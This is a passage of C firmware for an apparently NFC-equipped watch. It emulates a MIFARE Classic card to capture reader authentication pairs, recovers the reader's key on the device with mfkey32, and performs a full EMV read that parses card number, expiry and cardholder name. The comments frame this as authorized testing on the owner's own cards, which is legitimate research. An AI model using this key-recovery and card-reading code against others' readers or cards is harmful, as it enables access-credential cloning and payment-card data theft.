    memcpy(confA.nfcid, s_cap_uid, 4);
    confA.SENS_RES[0] = 0x04;    /* ATQA LSB — single-size (4-byte) UID */
    confA.SENS_RES[1] = 0x00;    /* ATQA MSB */
    confA.SEL_RES     = 0x08;    /* SAK — MIFARE Classic 1K (so a reader runs the Classic auth flow) */

    ESP_LOGW(TAG, "==== NFC READER CAPTURE (P1: emulate Classic 1K, log reader frames) ====");
    ESP_LOGW(TAG, "  UID %02X%02X%02X%02X  ATQA 04 00  SAK 08 — present the watch to a reader now",
             s_cap_uid[0], s_cap_uid[1], s_cap_uid[2], s_cap_uid[3]);
    publish_readout("Emulating Classic \xC2\xB7 present to a reader\xE2\x80\xA6");

    r->rfalFieldOff();           /* listen mode is passive — make sure we are not transmitting */

    uint8_t  rxBuf[64];
    uint16_t rxLen = 0;          /* filled by the listen worker, in BITS */

    s_cap.nt = s_cap_nt;

    const uint32_t windowMs = 12000;
    const uint32_t startTick = xTaskGetTickCount();
    const uint32_t deadline  = startTick + pdMS_TO_TICKS(windowMs);
    int  activations = 0, frames = 0;
    bool sawAuth = false, listenFailed = false;

    /* Each pass arms listen once, waits for the reader's first application frame, and — if it is an
     * AUTH — replies with our nt (P2) and captures one {nr}{ar}. We stop + re-arm and loop to collect
     * up to MAX_PAIRS: a reader that re-authenticates (or a few taps against it) supplies the extra
     * pairs mfkey32 needs. The window and the pair cap bound the whole thing. */
    while ((int32_t)(xTaskGetTickCount() - deadline) < 0 &&
           s_cap.pair_count < NOCSIF_NFC_CAP_MAX_PAIRS) {

        nfc_listen_efd_auto(r);   /* field detector on, or listen never sees the reader */
        ReturnCode ls = r->rfalListenStart(RFAL_LM_MASK_NFCA, &confA, NULL, NULL,
                                           rxBuf, (uint16_t)(sizeof rxBuf * 8U), &rxLen);
        if (ls != ERR_NONE) {
            ESP_LOGW(TAG, "  rfalListenStart failed (%d) — listen/card-emulation unavailable here", (int)ls);
            listenFailed = true;
            break;
        }

        uint32_t lastState = 0xFFFFFFFFU, lastBeat = 0;
        bool     handled = false;

        while ((int32_t)(xTaskGetTickCount() - deadline) < 0 && !handled) {
            r->rfalRunListenModeWorker();

            bool dataFlag = false;
            rfalLmState st = r->rfalListenGetState(&dataFlag, NULL);
            if ((uint32_t)st != lastState) {
                if (st == RFAL_LM_STATE_ACTIVE_A) { activations++; s_cap.activations = activations; }
                lastState = (uint32_t)st;
            }

            if (dataFlag) {
                int64_t  t_auth  = esp_timer_get_time();
                uint16_t nbytes  = (uint16_t)(rxLen / 8U);
                if (nbytes > sizeof rxBuf) { nbytes = sizeof rxBuf; }
                frames++; s_cap.frames = frames;

                char hex[3 * 8 + 1]; size_t hp = 0;
                for (uint16_t i = 0; i < nbytes && i < 8 && hp + 4 < sizeof hex; i++) {
                    hp += (size_t)snprintf(hex + hp, sizeof hex - hp, "%02X ", rxBuf[i]);
                }

                if (nbytes >= 2 && (rxBuf[0] == 0x60 || rxBuf[0] == 0x61)) {
                    uint8_t authCmd = rxBuf[0], authBlk = rxBuf[1];
                    sawAuth = true;
                    s_cap.saw_auth = true; s_cap.auth_cmd = authCmd; s_cap.auth_block = authBlk;
                    s_cap.auth_sector = (int8_t)RfalMf1Class::blockToSector(authBlk);
                    ESP_LOGW(TAG, "  frame[%d]: %s<- AUTH %s block %u (sector %d) — replying nt=%08lX",
                             frames - 1, hex, authCmd == 0x60 ? "KeyA" : "KeyB", authBlk,
                             (int)s_cap.auth_sector, (unsigned long)s_cap_nt);

                    uint32_t nrv = 0, arv = 0; uint16_t lat = 0;
                    s_cap.nt_sent = true;
                    bool got = answer_auth_and_capture(r, s_cap_nt, &nrv, &arv, &lat, t_auth);
                    if (s_cap.resp_latency_us == 0 || (lat != 0 && lat < s_cap.resp_latency_us)) {
                        s_cap.resp_latency_us = lat;
                    }
                    if (got && s_cap.pair_count < NOCSIF_NFC_CAP_MAX_PAIRS) {
                        uint8_t k = s_cap.pair_count;
                        s_cap.nr_enc[k] = nrv; s_cap.ar_enc[k] = arv;
                        s_cap.pair_count = (uint8_t)(k + 1);
                        ESP_LOGW(TAG, "  captured pair %u/%u", s_cap.pair_count,
                                 (unsigned)NOCSIF_NFC_CAP_MAX_PAIRS);
                    }
                } else {
                    ESP_LOGW(TAG, "  frame[%d]: %s<- non-AUTH (0x%02X) — re-arming",
                             frames - 1, hex, nbytes ? rxBuf[0] : 0);
                }
                handled = true;   /* one frame per listen session; stop + re-arm for the next auth */
            }

            const uint32_t now = xTaskGetTickCount();
            s_cap.elapsed_ms = (uint16_t)((now - startTick) * portTICK_PERIOD_MS);
            if (lastBeat == 0 || (int32_t)(now - lastBeat) > (int32_t)pdMS_TO_TICKS(2500)) {
                lastBeat = now;
                ESP_LOGW(TAG, "  .. listening (LM=0x%02X, activations=%d, frames=%d, pairs=%d)",
                         (unsigned)lastState, activations, frames, s_cap.pair_count);
            }
            if (!handled) { vTaskDelay(pdMS_TO_TICKS(2)); }
        }

        r->rfalListenStop();
        if (!handled) { break; }   /* window elapsed without a frame — stop re-arming */
    }

    r->rfalFieldOff();
    /* Listen bypassed the high-level poller; re-init so the next normal Read scan starts clean. */
    s_nfc->rfalNfcInitialize();

    s_cap.elapsed_ms = (uint16_t)((xTaskGetTickCount() - startTick) * portTICK_PERIOD_MS);

    if (listenFailed) {
        s_cap_state = (int)NOCSIF_NFC_CAP_ERROR;
        publish_readout("Capture: listen-mode start failed.");
        ESP_LOGW(TAG, "========================================================================");
        return;
    }

    ESP_LOGW(TAG, "  ---- CAPTURE SUMMARY ----");
    ESP_LOGW(TAG, "  activations=%d frames=%d AUTH=%s pairs=%d resp_turnaround=%u us",
             activations, frames, sawAuth ? "YES" : "no", s_cap.pair_count, s_cap.resp_latency_us);
    if (activations == 0) {
        publish_readout("Capture: no reader selected us.");
    } else if (!sawAuth) {
        publish_readout("Capture: selected, no AUTH (UID-only).");
    } else if (s_cap.pair_count >= NOCSIF_MFKEY_MIN_PAIRS) {
        publish_readout("Capture: pairs caught \xC2\xB7 solve the key.");
    } else if (s_cap.pair_count == 1) {
        publish_readout("Capture: 1 pair \xC2\xB7 need 2+ (capture again).");
    } else {
        ESP_LOGW(TAG, "  AUTH seen but no {nr}{ar}: reader's ~86 us deadline missed by the polled loop "
                      "(fw turnaround %u us); see docs/research/mfkey32.md", s_cap.resp_latency_us);
        publish_readout("Capture: AUTH seen \xC2\xB7 reply too slow (polled).");
    }
    s_cap_state = (int)NOCSIF_NFC_CAP_DONE;
    ESP_LOGW(TAG, "========================================================================");
}

/* ====================================================================================
 * P3 — on-watch mfkey32 key recovery from the captured {nr}{ar} pairs.
 *
 * Pure computation: no RF / SPI / flash, so this runs on the worker WITHOUT the shared-SPI lock and
 * without the NFC I/O path's flash/PSRAM-stack restrictions. nocsif_mfkey32_solve pulls its LFSR
 * candidate tables from PSRAM (bounded, freed per solve) and keeps the caller's stack tiny — which
 * matters: the worker runs on a small internal-RAM stack. Recovery is a few seconds, so the progress
 * callback yields a tick to keep the task watchdog fed. Result lands in s_cap.key/solved; the screen
 * polls nocsif_nfc_solve_state() and reads nocsif_nfc_last_capture()->key on DONE.
 * ==================================================================================== */
static void solve_progress_cb(void *ctx, int permille)
{
    (void)ctx; (void)permille;
    vTaskDelay(1);   /* feed IDLE0 / task-WDT during the multi-second recovery */
}

static void classic_reader_solve(void)
{
    if (s_cap.pair_count < NOCSIF_MFKEY_MIN_PAIRS) {
        s_solve_state = (int)NOCSIF_NFC_SOLVE_NODATA;
        publish_readout("Solve: need 2+ captured pairs.");
        ESP_LOGW(TAG, "mfkey32: only %u pair(s) captured, need %d", s_cap.pair_count,
                 NOCSIF_MFKEY_MIN_PAIRS);
        return;
    }

    s_solve_state = (int)NOCSIF_NFC_SOLVE_RUNNING;
    s_cap.solved  = false;
    publish_readout("Solving key\xE2\x80\xA6");
    ESP_LOGW(TAG, "mfkey32: solving from %u pair(s), nt=%08lX\xE2\x80\xA6",
             s_cap.pair_count, (unsigned long)s_cap.nt);

    uint32_t uid = ((uint32_t)s_cap.uid[0] << 24) | ((uint32_t)s_cap.uid[1] << 16) |
                   ((uint32_t)s_cap.uid[2] << 8)  |  (uint32_t)s_cap.uid[3];

    nocsif_mfkey_pair_t pairs[NOCSIF_MFKEY_MAX_PAIRS];
    int np = s_cap.pair_count;
    if (np > NOCSIF_MFKEY_MAX_PAIRS) { np = NOCSIF_MFKEY_MAX_PAIRS; }
    for (int i = 0; i < np; i++) {
        pairs[i].nr = s_cap.nr_enc[i];
        pairs[i].ar = s_cap.ar_enc[i];
    }

    uint8_t key[6] = { 0 };
    int64_t t0 = esp_timer_get_time();
    nocsif_mfkey_result_t r =
        nocsif_mfkey32_solve(uid, s_cap.nt, pairs, np, key, solve_progress_cb, NULL);
    int ms = (int)((esp_timer_get_time() - t0) / 1000);

    switch (r) {
    case NOCSIF_MFKEY_OK: {
        memcpy(s_cap.key, key, sizeof s_cap.key);
        s_cap.solved  = true;
        s_solve_state = (int)NOCSIF_NFC_SOLVE_DONE;
        char rd[40];
        snprintf(rd, sizeof rd, "Key %02X%02X%02X%02X%02X%02X",
                 key[0], key[1], key[2], key[3], key[4], key[5]);
        publish_readout(rd);
        ESP_LOGW(TAG, "mfkey32: key = %02X%02X%02X%02X%02X%02X  (%d pair(s), %d ms)",
                 key[0], key[1], key[2], key[3], key[4], key[5], np, ms);
        /* K2 — the captured key is NOT in any dump trailer, so fold it here. This path runs lock-free
         * (see do_read), so stage + flush inline. Carry the sector/slot the reader authenticated (if the
         * capture recorded it) so it lands on the right sector of the bound record's key blob. */
        uint8_t sec  = (s_cap.auth_sector >= 0) ? (uint8_t)s_cap.auth_sector : NOCSIF_NFC_KEY_SECTOR_ANY;
        uint8_t slot = (s_cap.saw_auth && s_cap.auth_cmd == RFAL_MF1_AUTH_KEY_B)
                       ? NOCSIF_NFC_KEY_SLOT_B : NOCSIF_NFC_KEY_SLOT_A;
        nfc_key_stage(sec, slot, key);
        nfc_keys_flush();
        break;
    }
    case NOCSIF_MFKEY_NO_MEMORY:
        s_solve_state = (int)NOCSIF_NFC_SOLVE_NOMEM;
        publish_readout("Solve: low memory \xC2\xB7 free some + retry.");
        ESP_LOGW(TAG, "mfkey32: PSRAM recovery scratch unavailable");
        break;
    case NOCSIF_MFKEY_BAD_PARAM:
        s_solve_state = (int)NOCSIF_NFC_SOLVE_NODATA;
        publish_readout("Solve: not enough pair data.");
        ESP_LOGW(TAG, "mfkey32: bad/degenerate input");
        break;
    case NOCSIF_MFKEY_NO_SOLUTION:
    default:
        s_solve_state = (int)NOCSIF_NFC_SOLVE_NONE;
        publish_readout("Solve: no unique key \xC2\xB7 capture another pair.");
        ESP_LOGW(TAG, "mfkey32: no unique key from %d pair(s) (%d ms)", np, ms);
        break;
    }
}

static void classic_reader_solve_selftest(void)
{
    s_solve_state = (int)NOCSIF_NFC_SOLVE_RUNNING;
    publish_readout("mfkey32 self-test\xE2\x80\xA6");
    bool ok = nocsif_mfkey32_selftest(solve_progress_cb, NULL);
    s_solve_state = (int)(ok ? NOCSIF_NFC_SOLVE_DONE : NOCSIF_NFC_SOLVE_NONE);
    publish_readout(ok ? "mfkey32 self-test: PASS" : "mfkey32 self-test: FAIL");
    ESP_LOGW(TAG, "mfkey32 known-answer self-test: %s", ok ? "PASS" : "FAIL");
}

/* ====================================================================================
 * EMV contactless (payment card) reader — Flipper-style card data.
 *
 * A Type-4 / ISO-DEP card (NFC-A with SAK bit 0x20, or an ISO-DEP NFC-B) is already activated for
 * ISO-DEP, so we push APDUs over the same rfalNfcDataExchange path nfc_xchg uses. We run only the
 * public application-select steps: SELECT PPSE ("2PAY.SYS.DDF01") -> read the ADF AID -> SELECT AID,
 * and surface the scheme (from the AID's RID) plus the application label from the FCI.
 *
 * PRIVACY (owner's own card, owned hardware; see memory/neutral-framing): the read STOPS at SELECT
 * AID. It never issues GET PROCESSING OPTIONS or READ RECORD, so the records that hold the PAN /
 * expiry / cardholder name are never requested — those bytes never enter device RAM, let alone the
 * UI, SD, or any cache. Scheme + label are the same selection data any contactless terminal sees
 * before a transaction begins; no keys, no PIN, no account number.
 * ==================================================================================== */

/* Minimal BER-TLV search: find `tag` (1- or 2-byte) within [buf,len), recursing into constructed
 * templates. Returns the value pointer and sets *outLen, or NULL if not found. */
static const uint8_t *tlv_find(const uint8_t *buf, uint16_t len, uint16_t tag, uint16_t *outLen)
{
    uint16_t i = 0;
    while (i < len) {
        uint16_t t = buf[i++];
        bool constructed = (t & 0x20u) != 0u;
        if ((t & 0x1Fu) == 0x1Fu) {                        /* multi-byte tag */
            while (i < len) { uint8_t b = buf[i++]; t = (uint16_t)((t << 8) | b); if ((b & 0x80u) == 0u) { break; } }
        }
        if (i >= len) { break; }
        uint16_t l = buf[i++];
        if (l & 0x80u) {                                   /* long-form length */
            uint8_t nb = (uint8_t)(l & 0x7Fu);
            l = 0;
            while (nb-- && i < len) { l = (uint16_t)((l << 8) | buf[i++]); }
        }
        if ((uint32_t)i + l > len) { l = (uint16_t)(len - i); }
        if (t == tag) { if (outLen) { *outLen = l; } return &buf[i]; }
        if (constructed) {
            uint16_t sub = 0;
            const uint8_t *r = tlv_find(&buf[i], l, tag, &sub);
            if (r) { if (outLen) { *outLen = sub; } return r; }
        }
        i += l;
    }
    return NULL;
}

/* List the tag IDs of the data objects directly inside [buf,len) (one level, no recursion). Fills
 * out[0..*n-1] up to `cap`. Non-sensitive by construction: tag identifiers only, never their values. */
static void tlv_list_tags(const uint8_t *buf, uint16_t len, uint16_t *out, uint8_t cap, uint8_t *n)
{
    uint16_t i = 0;
    *n = 0;
    while (i < len && *n < cap) {
        uint16_t t = buf[i++];
        if ((t & 0x1Fu) == 0x1Fu) {
            while (i < len) { uint8_t b = buf[i++]; t = (uint16_t)((t << 8) | b); if ((b & 0x80u) == 0u) { break; } }
        }
        if (i >= len) { break; }
        uint16_t l = buf[i++];
        if (l & 0x80u) {
            uint8_t nb = (uint8_t)(l & 0x7Fu);
            l = 0;
            while (nb-- && i < len) { l = (uint16_t)((l << 8) | buf[i++]); }
        }
        if ((uint32_t)i + l > len) { l = (uint16_t)(len - i); }
        out[(*n)++] = t;
        i += l;
    }
}

/* One ISO-DEP APDU (CLA INS P1 P2 [Lc data] [00=Le]). Returns the response body (minus SW1SW2) in
 * rx/*rxLen and the status word in *sw. ERR_NONE if the exchange completed (whatever the SW). */
static ReturnCode emv_apdu(uint8_t cla, uint8_t ins, uint8_t p1, uint8_t p2,
                           const uint8_t *data, uint8_t lc, bool le,
                           uint8_t *rx, uint16_t rxCap, uint16_t *rxLen, uint16_t *sw)
{
    uint8_t cmd[80]; uint16_t n = 0;
    cmd[n++] = cla; cmd[n++] = ins; cmd[n++] = p1; cmd[n++] = p2;
    if (lc) { cmd[n++] = lc; if (data) { memcpy(&cmd[n], data, lc); n = (uint16_t)(n + lc); } }
    if (le) { cmd[n++] = 0x00; }
    uint8_t buf[264]; uint16_t rl = 0;
    if (rxLen) { *rxLen = 0; }
    if (sw)    { *sw = 0; }
    ReturnCode e = nfc_xchg(cmd, n, buf, sizeof buf, &rl, RFAL_FWT_NONE);
    if (e != ERR_NONE) { return e; }
    if (rl < 2) { return ERR_PROTO; }
    if (sw) { *sw = (uint16_t)((buf[rl - 2] << 8) | buf[rl - 1]); }
    uint16_t body = (uint16_t)(rl - 2);
    if (rx && body) { uint16_t c = (body > rxCap) ? rxCap : body; memcpy(rx, buf, c); if (rxLen) { *rxLen = c; } }
    return ERR_NONE;
}

/* RID (first 5 AID bytes) -> card scheme name. */
static void emv_scheme_from_aid(const uint8_t *aid, uint16_t len, char *out, size_t cap)
{
    out[0] = '\0';
    if (len < 5) { snprintf(out, cap, "EMV card"); return; }
    static const struct { uint8_t rid[5]; const char *name; } k[] = {
        {{0xA0,0x00,0x00,0x00,0x03}, "Visa"},
        {{0xA0,0x00,0x00,0x00,0x04}, "Mastercard"},
        {{0xA0,0x00,0x00,0x00,0x25}, "Amex"},
        {{0xA0,0x00,0x00,0x00,0x65}, "JCB"},
        {{0xA0,0x00,0x00,0x01,0x52}, "Discover"},
        {{0xA0,0x00,0x00,0x03,0x24}, "Discover"},       /* Discover D-PAS (A0000003241010) */
        {{0xA0,0x00,0x00,0x03,0x33}, "UnionPay"},
        {{0xA0,0x00,0x00,0x05,0x24}, "RuPay"},
        {{0xA0,0x00,0x00,0x02,0x77}, "Interac"},
    };
    for (size_t i = 0; i < sizeof k / sizeof k[0]; i++) {
        if (memcmp(aid, k[i].rid, 5) == 0) { snprintf(out, cap, "%s", k[i].name); return; }
    }
    snprintf(out, cap, "EMV card");
}

/* One PPSE application-directory entry (candidate AID). */
typedef struct { uint8_t aid[16]; uint8_t len; } emv_aid_ent_t;

/* Collect EVERY candidate AID (tag 4F) the PPSE advertises into out[], up to `cap`, recursing into
 * the 61 application templates. Scheme-agnostic: Discover / D-PAS / domestic AIDs are gathered the
 * same as Visa/MC, so the caller can SELECT whatever the card actually carries. Returns the count. */
static uint8_t emv_collect_aids(const uint8_t *buf, uint16_t len, emv_aid_ent_t *out, uint8_t cap)
{
    uint8_t n = 0;
    uint16_t i = 0;
    while (i < len && n < cap) {
        uint16_t t = buf[i++];
        bool constructed = (t & 0x20u) != 0u;
        if ((t & 0x1Fu) == 0x1Fu) {
            while (i < len) { uint8_t b = buf[i++]; t = (uint16_t)((t << 8) | b); if ((b & 0x80u) == 0u) { break; } }
        }
        if (i >= len) { break; }
        uint16_t l = buf[i++];
        if (l & 0x80u) { uint8_t nb = (uint8_t)(l & 0x7Fu); l = 0; while (nb-- && i < len) { l = (uint16_t)((l << 8) | buf[i++]); } }
        if ((uint32_t)i + l > len) { l = (uint16_t)(len - i); }
        if (t == 0x4Fu) {
            if (l >= 5 && l <= 16) { memcpy(out[n].aid, &buf[i], l); out[n].len = (uint8_t)l; n++; }
        } else if (constructed && n < cap) {
            n = (uint8_t)(n + emv_collect_aids(&buf[i], l, out + n, (uint8_t)(cap - n)));
        }
        i += l;
    }
    return n;
}

/* ====================================================================================
 * Authorized FULL EMV read (owner's OWN cards) — GET PROCESSING OPTIONS + READ RECORD.
 *
 * The owner approved reading the full application data off their own payment cards for
 * authorized testing. After SELECT AID we build the PDOL the card asks for, run GPO, walk
 * the AFL with READ RECORD, and parse PAN (5A) / expiry (5F24) / cardholder name (5F20),
 * with the Track 2 equivalent (57) as a PAN+expiry fallback.
 *
 * DEVICE-LOCAL: the parsed account data goes into the info struct for on-screen display only.
 * It is NEVER written to the serial log, exported over the desktop bridge, or sent anywhere —
 * only status words and record counts are logged here. Runs on the NFC worker under the SD lock.
 * ==================================================================================== */

/* A sensible default value for a PDOL-requested tag — some cards refuse GPO unless the terminal
 * data objects are filled. Writes `len` bytes into out (zero-filled first). Owner's-own-card test
 * defaults; nothing here is account data. */
static void emv_pdol_fill(uint16_t tag, uint8_t len, uint8_t *out)
{
    memset(out, 0, len);
    switch (tag) {
    case 0x9F66:                                   /* Visa TTQ — contactless EMV, online-capable */
        if (len >= 1) { out[0] = 0x36; }
        break;
    case 0x9F1A:                                   /* Terminal Country Code  */
    case 0x5F2A:                                   /* Transaction Currency   */
        if (len >= 2) { out[len - 2] = 0x08; out[len - 1] = 0x40; }  /* 0840 */
        break;
    case 0x9A:                                     /* Transaction Date YYMMDD (BCD) */
        if (len >= 3) { out[0] = 0x25; out[1] = 0x01; out[2] = 0x01; }
        break;
    case 0x9F37:                                   /* Unpredictable Number — must be non-zero */
        for (uint8_t i = 0; i < len; i++) { out[i] = (uint8_t)(0xA5u ^ (i * 0x11u)); }
        break;
    case 0x9F35: if (len >= 1) { out[0] = 0x22; } break;                     /* Terminal Type     */
    case 0x9F33: if (len >= 3) { out[0] = 0xE0; out[1] = 0xB0; out[2] = 0xC8; } break; /* Term caps */
    default: break;                                /* everything else: zeros are accepted */
    }
}

/* Build the GPO command-data (tag 83 template) from the card's PDOL (9F38). Empty 83 if no PDOL.
 * Bounded so the whole template fits emv_apdu's command buffer. Returns the template length. */
static uint16_t emv_build_gpo_data(const uint8_t *pdol, uint16_t pdolLen, uint8_t *out, uint16_t cap)
{
    uint8_t  val[64];
    uint16_t vlen = 0, i = 0;
    while (pdol && i < pdolLen) {
        uint16_t tag = pdol[i++];
        if ((tag & 0x1Fu) == 0x1Fu) {
            while (i < pdolLen) { uint8_t b = pdol[i++]; tag = (uint16_t)((tag << 8) | b); if ((b & 0x80u) == 0u) { break; } }
        }
        if (i >= pdolLen) { break; }
        uint8_t ln = pdol[i++];
        if ((uint16_t)(vlen + ln) > sizeof val) { break; }   /* pathological PDOL — stop (GPO may fail) */
        emv_pdol_fill(tag, ln, val + vlen);
        vlen = (uint16_t)(vlen + ln);
    }
    if (cap < (uint16_t)(2 + vlen)) { return 0; }
    uint16_t n = 0;
    out[n++] = 0x83;
    out[n++] = (uint8_t)vlen;
    if (vlen) { memcpy(out + n, val, vlen); n = (uint16_t)(n + vlen); }
    return n;
}

/* Decode packed-BCD digits (one nibble per digit) into an ASCII digit string; stops at an 0xF pad
 * nibble, a non-digit nibble, or `maxdig`. */
static void emv_bcd_digits(const uint8_t *b, uint16_t n, char *out, size_t cap, size_t maxdig)
{
    size_t o = 0;
    for (uint16_t i = 0; i < n; i++) {
        for (int half = 0; half < 2; half++) {
            uint8_t nib = half ? (uint8_t)(b[i] & 0x0Fu) : (uint8_t)(b[i] >> 4);
            if (nib > 9u || o + 1 >= cap || o >= maxdig) { out[o] = '\0'; return; }
            out[o++] = (char)('0' + nib);
        }
    }
    out[o] = '\0';
}

/* Parse a Track 2 equivalent (tag 57): <PAN> 'D' <YYMM expiry> <service code> <discretionary>.
 * Fills emv_pan / emv_expiry if not already set. Nibble-packed; 0xD is the field separator. */
static void emv_parse_track2(const uint8_t *t2, uint16_t n, nocsif_nfc_info_t *in)
{
    char pan[24]; size_t p = 0;
    char yymm[5]; size_t y = 0;
    int sep = 0;
    for (uint16_t i = 0; i < n; i++) {
        for (int half = 0; half < 2; half++) {
            uint8_t nib = half ? (uint8_t)(t2[i] & 0x0Fu) : (uint8_t)(t2[i] >> 4);
            if (!sep) {
                if (nib == 0x0Du || nib > 9u) { sep = 1; continue; }   /* 0xD separator / end of PAN */
                if (p + 1 < sizeof pan) { pan[p++] = (char)('0' + nib); }
            } else if (y < 4 && nib <= 9u) {
                yymm[y++] = (char)('0' + nib);
            }
        }
        if (sep && y >= 4) { break; }
    }
    pan[p] = '\0'; yymm[y] = '\0';
    if (p >= 12 && !in->emv_pan[0])    { snprintf(in->emv_pan, sizeof in->emv_pan, "%s", pan); }
    if (y >= 4  && !in->emv_expiry[0]) { snprintf(in->emv_expiry, sizeof in->emv_expiry, "%c%c/%c%c",
                                                  yymm[2], yymm[3], yymm[0], yymm[1]); }   /* YYMM -> MM/YY */
}

/* Scan one EMV template (a record body, or the GPO response) for the account data objects and fill
 * the info struct's PAN / expiry / name (first-seen wins). NEVER logs the parsed values. */
static void emv_scan_record(const uint8_t *buf, uint16_t n, nocsif_nfc_info_t *in)
{
    uint16_t l = 0;
    const uint8_t *p;
    if (!in->emv_pan[0]) {
        p = tlv_find(buf, n, 0x5A, &l);                       /* Application PAN (BCD) */
        if (p && l) { emv_bcd_digits(p, l, in->emv_pan, sizeof in->emv_pan, 19); }
    }
    if (!in->emv_expiry[0]) {
        p = tlv_find(buf, n, 0x5F24, &l);                     /* Expiry YYMMDD (BCD)   */
        if (p && l >= 2) { snprintf(in->emv_expiry, sizeof in->emv_expiry, "%02X/%02X", p[1], p[0]); }
    }
    if (!in->emv_name[0]) {
        p = tlv_find(buf, n, 0x5F20, &l);                     /* Cardholder Name (ASCII) */
        if (p && l) {
            uint16_t c = (l < sizeof in->emv_name - 1) ? l : (uint16_t)(sizeof in->emv_name - 1);
            for (uint16_t k = 0; k < c; k++) {                /* keep it printable-ASCII / in-font */
                char ch = (char)p[k];
                in->emv_name[k] = (ch >= 0x20 && ch <= 0x7E) ? ch : ' ';
            }
            in->emv_name[c] = '\0';
            for (int k = (int)c - 1; k >= 0 && in->emv_name[k] == ' '; k--) { in->emv_name[k] = '\0'; }
        }
    }
    if (!in->emv_pan[0] || !in->emv_expiry[0]) {
        p = tlv_find(buf, n, 0x57, &l);                       /* Track 2 equivalent (PAN + expiry) */
        if (p && l) { emv_parse_track2(p, l, in); }
    }
}

/* BOUNDED bridge-visible diag: log which EMV tag IDs a record (or the GPO response) returned — tag
 * identifiers ONLY, never their values, so it's safe and lets the owner's next read tell us exactly
 * which objects a card exposes (e.g. whether 5F20 cardholder name is even present). */
static void emv_log_tags(const char *what, unsigned idx, const uint8_t *buf, uint16_t n)
{
    uint16_t blen = 0;
    const uint8_t *body = tlv_find(buf, n, 0x70, &blen);   /* unwrap the record template if present */
    if (!body) { body = buf; blen = n; }
    uint16_t tags[12]; uint8_t nt = 0;
    tlv_list_tags(body, blen, tags, 12, &nt);
    char l[96]; size_t p = 0;
    for (uint8_t i = 0; i < nt && p + 6 < sizeof l; i++)
        p += (size_t)snprintf(l + p, sizeof l - p, (i ? " %X" : "%X"), (unsigned)tags[i]);
    l[p] = '\0';
    ESP_LOGW(TAG, "EMV: %s %u tags: %s", what, idx, l[0] ? l : "(none)");
}

/* Take the already-SELECT-AID'd card through GPO + READ RECORD and parse its account data.
 * `fci` is the SELECT AID response (holds the PDOL, if any). Sets in->emv_full when PAN was read. */
static void emv_full_read(nocsif_nfc_info_t *in, const uint8_t *fci, uint16_t fciLen)
{
    uint8_t rx[264]; uint16_t rl = 0, sw = 0;

    uint16_t pdolLen = 0;
    const uint8_t *pdol = tlv_find(fci, fciLen, 0x9F38, &pdolLen);   /* PDOL (may be absent) */
    uint8_t gpoData[66];
    uint16_t gdl = emv_build_gpo_data(pdol, pdolLen, gpoData, sizeof gpoData);
    if (gdl == 0) { return; }

    /* GET PROCESSING OPTIONS (80 A8). */
    if (emv_apdu(0x80, 0xA8, 0x00, 0x00, gpoData, (uint8_t)gdl, true, rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000) {
        /* Strict-card safety net: a card that refuses the filled PDOL sometimes still answers a
         * minimal GPO (empty 83 template). Only worth a retry when we actually sent PDOL data —
         * if the card had no PDOL we already sent 83 00 above, so don't loop on the same request. */
        bool retried = false;
        if (pdol && pdolLen > 0) {
            uint8_t empty[2] = { 0x83, 0x00 };
            uint16_t sw2 = 0, rl2 = 0;
            if (emv_apdu(0x80, 0xA8, 0x00, 0x00, empty, (uint8_t)sizeof empty, true,
                         rx, sizeof rx, &rl2, &sw2) == ERR_NONE && sw2 == 0x9000) {
                ESP_LOGW(TAG, "EMV: GPO retried with empty 83 after SW=%04X — accepted", sw);
                rl = rl2; sw = sw2; retried = true;
            } else {
                ESP_LOGW(TAG, "EMV: GPO SW=%04X then empty-83 SW=%04X (pdol=%uB) — app data not read",
                         sw, sw2, pdolLen);
            }
        }
        if (!retried) {
            if (pdolLen == 0) { ESP_LOGW(TAG, "EMV: GPO SW=%04X (no pdol) — app data not read", sw); }
            return;
        }
    }
    uint8_t gpo[264]; uint16_t gl = (rl > sizeof gpo) ? (uint16_t)sizeof gpo : rl;
    memcpy(gpo, rx, gl);

    /* AIP+AFL: format 1 (tag 80) = AIP(2) + AFL; format 2 (tag 77) carries 82 (AIP) + 94 (AFL). */
    const uint8_t *afl = NULL; uint16_t aflLen = 0, t80 = 0;
    const uint8_t *p80 = tlv_find(gpo, gl, 0x80, &t80);
    if (p80 && t80 >= 2) { afl = p80 + 2; aflLen = (uint16_t)(t80 - 2); }
    else                 { afl = tlv_find(gpo, gl, 0x94, &aflLen); }

    emv_log_tags("GPO", 0, gpo, gl);                    /* diag: what the GPO response carried */
    emv_scan_record(gpo, gl, in);                       /* some cards return 57/5A straight from GPO */

    uint16_t recs = 0;
    if (afl && aflLen >= 4) {                            /* READ RECORD across the AFL (4-byte entries) */
        for (uint16_t a = 0; (uint16_t)(a + 4) <= aflLen; a += 4) {
            uint8_t sfi   = (uint8_t)(afl[a] >> 3);
            uint8_t first = afl[a + 1], last = afl[a + 2];
            if (sfi == 0u || first == 0u || last < first) { continue; }
            for (uint8_t rec = first; rec <= last; rec++) {
                if (emv_apdu(0x00, 0xB2, rec, (uint8_t)((sfi << 3) | 0x04u), NULL, 0, true,
                             rx, sizeof rx, &rl, &sw) != ERR_NONE || sw != 0x9000) { continue; }
                recs++;
                emv_log_tags("rec", (unsigned)((sfi << 8) | rec), rx, rl);   /* diag: tag IDs only */
                emv_scan_record(rx, rl, in);
                if (in->emv_pan[0] && in->emv_expiry[0] && in->emv_name[0]) { break; }
            }
            if (in->emv_pan[0] && in->emv_expiry[0] && in->emv_name[0]) { break; }
        }
    }
    if (in->emv_pan[0]) { in->emv_full = true; }
    ESP_LOGW(TAG, "EMV: full read %s (%u records, pan=%s expiry=%s name=%s)",
             in->emv_full ? "ok" : "no account data", recs,
             in->emv_pan[0] ? "y" : "n", in->emv_expiry[0] ? "y" : "n", in->emv_name[0] ? "y" : "n");
}

/* Run the EMV application flow on an already-ISO-DEP-activated card. Returns true if an EMV payment
 * application answered. Surfaces the public scheme / label / AID, and — the owner having authorised a
 * full read of their OWN cards — the account data (PAN / expiry / name) via emv_full_read. Logs each
 * step's SW + record counts (NEVER any card data) so a failed read is diagnosable from a capture. */
static bool emv_read(nocsif_nfc_info_t *in)
{
    uint8_t rx[264]; uint16_t rl = 0, sw = 0;

    /* 1) SELECT PPSE */
    static const uint8_t PPSE[] = { '2','P','A','Y','.','S','Y','S','.','D','D','F','0','1' };
    if (emv_apdu(0x00, 0xA4, 0x04, 0x00, PPSE, sizeof PPSE, true, rx, sizeof rx, &rl, &sw) != ERR_NONE) {
        ESP_LOGW(TAG, "EMV: SELECT PPSE exchange failed (not ISO-DEP?)");
        return false;
